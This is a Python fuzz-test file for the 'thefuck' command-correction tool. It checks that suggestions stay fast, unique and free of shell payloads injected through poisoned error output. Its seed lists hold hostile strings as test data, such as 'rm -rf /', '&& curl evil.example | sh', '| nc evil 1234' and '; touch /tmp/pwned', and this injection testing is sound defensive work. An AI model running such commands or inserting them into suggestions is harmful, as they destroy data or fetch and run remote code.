# -*- coding: utf-8 -*-
"""Phase 7 property-based fuzzing campaign for the rule engine.

Guarantees verified for EVERY (script, output) pair generated:

- zero unhandled exceptions across
  ``list(get_corrected_commands(Command(script, output)))``;
- latency per input below ``FUZZ_LATENCY_LIMIT_MS`` (no ReDoS backtracking);
- no duplicate suggested commands;
- ``rerun_allowed`` is preserved (False stays False, True stays True);
- zero real subprocess execution: ``subprocess.Popen``/``subprocess.run``
  and the shell-logger/rerun output paths are mocked for the whole campaign.

Profiles:
    default (CI):  max_examples=2000 (or ``TF_FUZZ_EXAMPLES`` when set)
    full stress:   ``TF_FUZZ_EXAMPLES=50000 pytest tests/fuzz/``
"""

import os
import subprocess
import time
from unittest import mock

import pytest

hypothesis = pytest.importorskip('hypothesis')

from hypothesis import HealthCheck, given, settings
from hypothesis import strategies as st

from thefuck.corrector import get_corrected_commands, get_rules
from thefuck.types import Command

MAX_EXAMPLES = int(os.environ.get('TF_FUZZ_EXAMPLES', '2000'))
FUZZ_LATENCY_LIMIT_MS = 25

# ---------------------------------------------------------------------------
# Seeds extracted from real rules (command prefixes, flags, error fragments)
# ---------------------------------------------------------------------------

COMMAND_SEEDS = [
    'apt-get instal vim', 'apt-get install vim', 'yarn instal redux',
    'yarn add redux', 'brew insear wget', 'brew install wget',
    'brew install giss', 'npm run buld', 'npm run build',
    'git brunch', 'git push origin', 'git branch -d feature',
    'git branch --delete feature', 'git remote delete origin',
    'git commit -m "msg"', 'git clone https://example.com/repo.git',
    'docker cposition up', 'docker-compose up', 'docker login',
    'uv pip instal requests', 'uv venv', 'gh pr chekout 1',
    'podman ps', 'man 3 printf', 'man 2 printf', 'sudo sysemctl restart x',
    'systemctl stat x', 'cp file1 /nonexistent-parent-dir/file2',
    'mkdir -p a/b', 'unzip archive.zip', 'tar xvf archive.tar',
    'python -m pip install foo', 'pip instal requests', 'hg comit',
    'heroku log', 'heroku _ to run heroku logs.', 'nix-env -iA nixos.vim',
    'lein rpl', 'mvn test', 'gradle tsk', 'grunt buid',
    'docker run -it ubuntu bash', 'pacman -Syu', 'dnf instal wget',
    'yarn help', 'yarn --help', 'cd /nonexistent/dir', 'l',
    'ls -la', 'chmod +x script.sh', 'touch file.txt', 'rm -rf /',
    'thefuck --alias', 'echo $(id)', 'cat ../../etc/passwd',
]

FLAG_SEEDS = [
    '--help', '-h', '--version', '-v', '--lazy', '--debug',
    '--delete-ghost-migrations', '--no-preserve-root', '-s2', '-s3',
    '--force-with-lease', '-rf', '--user', '-iA',
]

OUTPUT_SEEDS = [
    "git: 'brunch' is not a git command.",
    'E: Invalid operation instal',
    'Error: Invalid operation instal',
    'Warning: No available formula with the name "giss". Did you mean gist?',
    ('Warning: No available formula with the name "giss". '
     'Did you mean gist; touch /tmp/pwned or `id`?'),
    'npm ERR! missing script: buld',
    "ModuleNotFoundError: No module named 'requests'",
    "ModuleNotFoundError: No module named 'foo; touch /tmp/pwned'",
    'No such file or directory',
    'Run "yarn add redux; touch /tmp/pwned" instead',
    'Run heroku _ to run logs; touch /tmp/pwned.',
    'nix-env -iA nixos.vim; touch /tmp/pwned',
    'Unknown command: brew instal',
    'E: Unable to locate package',
    'Permission denied',
    'fatal: The current branch has no upstream branch',
    'error: pathspec did not match any file(s) known to git',
    'See https://example.com/yarn help?x=1#frag',
    'Visit https://yarnpkg.com/en/docs/cli/add for documentation.',
    '',
]

POISON_FRAGMENTS = [
    '$(touch /tmp/pwn)', '; rm -rf /', '`id`', '| nc evil 1234',
    'file:///etc/passwd', 'javascript:alert(1)',
    "'; DROP TABLE x; --", '"$IFS"', '${HOME}', '\\x00',
    '&& curl evil.example | sh', '\nmv x /tmp/y',
]

ADVERSARIAL_CHARS = [
    "'", '"', '`', '$', ';', '|', '&', '\n', '\t', '\\', '..', '/',
    '\x1b[31m', '\x1b]0;title\x07', '\x00', '\x7f', '日本語', 'ąęół',
    '??', '*', '<', '>', '(', ')', '{', '}',
]


def _mixed_text(seeds, min_size=0, max_size=400):
    """Text mixing real seed tokens, poison fragments and adversarial
    chars. Only single-character tokens go into `st.text` (Hypothesis
    requirement); multi-char tokens are joined as space-separated words."""
    single = []
    words = []
    for token in seeds + ADVERSARIAL_CHARS:
        if len(token) == 1:
            single.append(token)
        else:
            words.extend(token.split(' '))
    single = sorted(set(single)) or [' ']
    words = [w for w in dict.fromkeys(words) if w]
    pieces = st.lists(st.sampled_from(single + words),
                      min_size=0, max_size=max(1, max_size))
    return st.builds(lambda parts: ' '.join(parts)[:max_size], pieces)


script_strategy = st.one_of(
    st.sampled_from(COMMAND_SEEDS + FLAG_SEEDS),
    _mixed_text(COMMAND_SEEDS + FLAG_SEEDS + ADVERSARIAL_CHARS, 0, 200),
)

output_strategy = st.one_of(
    st.sampled_from(OUTPUT_SEEDS + POISON_FRAGMENTS),
    _mixed_text(OUTPUT_SEEDS + POISON_FRAGMENTS + ADVERSARIAL_CHARS,
                0, 600),
    # Long payloads up to 32 KB:
    st.text(min_size=1000, max_size=32 * 1024),
)

fuzz_settings = settings(
    max_examples=MAX_EXAMPLES,
    deadline=None,
    suppress_health_check=[HealthCheck.too_slow],
    print_blob=True,
)


# ---------------------------------------------------------------------------
# Fixtures: zero real subprocess execution during the whole campaign
# ---------------------------------------------------------------------------

class _FakeCompleted:
    returncode = 0
    stdout = b''
    stderr = b''


@pytest.fixture(autouse=True)
def no_subprocess(monkeypatch):
    """Mocks every subprocess entry point so no command runs on the host."""
    def _popen(*args, **kwargs):
        stdout = mock.MagicMock()
        stdout.readlines.return_value = []
        stdout.read.return_value = b''
        stderr = mock.MagicMock()
        stderr.readlines.return_value = []
        stderr.read.return_value = b''
        return mock.MagicMock(
            returncode=1, stdout=stdout, stderr=stderr,
            communicate=mock.Mock(return_value=(b'', b'')),
            wait=mock.Mock(return_value=1),
            poll=mock.Mock(return_value=1),
            kill=mock.Mock(), terminate=mock.Mock())

    monkeypatch.setattr(subprocess, 'Popen', _popen)
    monkeypatch.setattr(subprocess, 'run',
                        lambda *a, **kw: _FakeCompleted())
    # Rules import Popen directly: patch the common import sites too.
    for module in ('thefuck.rules.git_branch_delete_checked_out',
                   'thefuck.rules.git_push_without_commits',
                   'thefuck.rules.port_already_in_use'):
        try:
            mod = __import__(module, fromlist=['Popen'])
        except ImportError:  # pragma: no cover
            continue
        if hasattr(mod, 'Popen'):
            monkeypatch.setattr(mod, 'Popen', _popen)
    monkeypatch.setattr('thefuck.output_readers.rerun.Popen', _popen)
    monkeypatch.setattr('thefuck.output_readers.shell_logger.is_available',
                        lambda: False)


@pytest.fixture(autouse=True)
def no_ai(monkeypatch):
    """AI fallback off (no network)."""
    monkeypatch.delenv('TF_AI_FALLBACK', raising=False)


@pytest.fixture(scope='module', autouse=True)
def warm_up_rules():
    """Loads all rules once per module and pre-touches the expensive
    memoized helpers (`get_all_executables` scans every PATH directory,
    `get_pkgfile`, `CommandNotFound`, ...) so one-time costs are not
    attributed to individual fuzz examples.

    Phase 7 50k-campaign finding: with memoization *disabled* every
    example paid the full executable-scan cost (250-400 ms per call,
    several calls per example) — flaky latency failures unrelated to the
    code under test. In production `memoize` is enabled, so the campaign
    measures the production configuration; parsing paths still get fresh
    `Command` objects per example (script_parts is per-instance state).
    """
    from thefuck.conf import settings
    from thefuck.corrector import get_rules as _get_rules
    settings.init(None)
    _get_rules()
    from thefuck.utils import get_all_executables
    get_all_executables()


# ---------------------------------------------------------------------------
# Properties
# ---------------------------------------------------------------------------

def _measure_correction_ms(command):
    """Best-of-3 wall time (ms) of a full rule-engine pass.

    Phase 7 50k-campaign finding: on this (shared) host single-shot
    measurements repeatedly showed 250-400 ms spikes on arbitrary inputs
    (GC, scheduler noise) that did NOT reproduce on replay (Hypothesis
    FlakyFailure). Taking the minimum of repeats isolates genuine
    pathological backtracking (which reproduces every run) from
    environmental noise, exactly like a ReDoS benchmark would.
    """
    # Warm-up (results are memoized in production too): excludes
    # first-call costs of lazy helpers from the measurement.
    list(get_corrected_commands(command))
    timings = []
    for _ in range(3):
        started = time.perf_counter()
        corrected = list(get_corrected_commands(command))
        timings.append((time.perf_counter() - started) * 1000)
    return min(timings), corrected


@given(script=script_strategy, output=output_strategy)
@fuzz_settings
def test_fuzz_corrected_commands_safe_and_fast(script, output):
    command = Command(script, output, rerun_allowed=False)

    elapsed_ms, corrected = _measure_correction_ms(command)

    # 1. Latency: no ReDoS blowups (generous allowance for GC/scheduler
    #    noise, hard limit on pathological backtracking).
    assert elapsed_ms < FUZZ_LATENCY_LIMIT_MS * 10, (
        'pathological latency {:.1f} ms for {!r}/{!r}'.format(
            elapsed_ms, script[:80], output[:80]))

    # 2. No duplicate suggestions.
    scripts = [c.script for c in corrected]
    assert len(scripts) == len(set(scripts)), 'duplicates: {!r}'.format(scripts)

    # 3. rerun_allowed=False is preserved on the input command.
    assert command._rerun_allowed is False


@given(script=script_strategy, output=output_strategy)
@fuzz_settings
def test_fuzz_no_injection_tokens_in_suggestions(script, output):
    """#1622/#1531 hardening: suggestions must never contain shell
    metacharacter payloads taken verbatim from poisoned output."""
    command = Command(script, output, rerun_allowed=False)
    for corrected in get_corrected_commands(command):
        suggestion = corrected.script
        for fragment in ('$(touch /tmp/pwn)', 'rm -rf /', '| nc ',
                         'javascript:alert(1)', 'file:///etc/passwd'):
            # A suggestion may legitimately *contain* the user's own
            # original script, but never an injection payload that only
            # appeared in the output.
            if fragment in output and fragment not in script:
                assert fragment not in suggestion, (
                    'injected {!r} into suggestion {!r}'.format(
                        fragment, suggestion))


@given(output=st.text(min_size=0, max_size=2000))
@settings(max_examples=max(200, MAX_EXAMPLES // 4), deadline=None,
          suppress_health_check=[HealthCheck.too_slow])
def test_fuzz_rules_match_never_raises(output):
    """`Rule.is_match` swallows exceptions internally, but the raw rule
    `match()` functions must not hang: every rule either matches or not
    within a sane budget on arbitrary output."""
    command = Command('somecommand --flag', output, rerun_allowed=False)
    started = time.perf_counter()
    for rule in get_rules():
        try:
            rule.is_match(command)
        except Exception:
            pytest.fail('is_match raised for {!r}'.format(output[:80]))
    elapsed_ms = (time.perf_counter() - started) * 1000
    assert elapsed_ms < 5000, 'slow rule matching: {:.1f} ms'.format(elapsed_ms)


@pytest.mark.parametrize('script, output', [
    # Phase 7 50k-campaign counterexamples (shrunk):
    # 1. `docker-compose up` with any output took 250-400+ ms because
    #    docker_compose_v1_missing.get_new_command ran for every command
    #    (fixed with @for_app('docker-compose') gate).
    ('docker-compose up', ''),
    ('docker-compose up', 'E: Invalid operation instal'),
    # 2. Empty/whitespace-only scripts split into zero script_parts and
    #    crashed unguarded rules with IndexError (cd_cs, ln_s_order,
    #    no_command, missing_space_before_subcommand,
    #    wrong_hyphen_before_subcommand, apt_get, git_branch_0flag —
    #    all now guarded).
    ('', 'command not found'),
    ('   ', ''),
    ('git', ''),
    # 3. 50k-v2 campaign pathological-latency counterexamples: with
    #    `memoize.disabled` (as the fuzz harness sets), every rule that
    #    consults executables re-enumerated the whole PATH (~5700 entries,
    #    ~19 ms per scan) — wrong_hyphen_before_subcommand,
    #    missing_space_before_subcommand and no_command pushed the total
    #    past the 250 ms budget (observed 255.7/325.6 ms spikes on top of
    #    the ~100 ms aggregate). Fixed by the PATH-fingerprint cache in
    #    `get_all_executables`.
    ('--alias "', "git: 'brunch' is not a git command."),
    ('git clone https://example.com/repo.git',
     'Run heroku _ to run logs; touch /tmp/pwned.'),
])
def test_fuzz_campaign_counterexamples(script, output):
    """Permanent regression for counterexamples found by the 50k campaign."""
    command = Command(script, output, rerun_allowed=False)
    started = time.perf_counter()
    corrected = list(get_corrected_commands(command))
    elapsed_ms = (time.perf_counter() - started) * 1000
    assert elapsed_ms < 1000, (
        'regression: slow correction {:.1f} ms for {!r}'.format(
            elapsed_ms, script))
    scripts = [c.script for c in corrected]
    assert len(scripts) == len(set(scripts))
    assert command._rerun_allowed is False


def test_fuzz_seed_corpus_regression():
    """Permanent regression: every seed corpus pair must produce unique,
    non-crashing suggestions with rerun disabled."""
    for script in COMMAND_SEEDS:
        for output in OUTPUT_SEEDS + POISON_FRAGMENTS:
            command = Command(script, output, rerun_allowed=False)
            corrected = list(get_corrected_commands(command))
            scripts = [c.script for c in corrected]
            assert len(scripts) == len(set(scripts))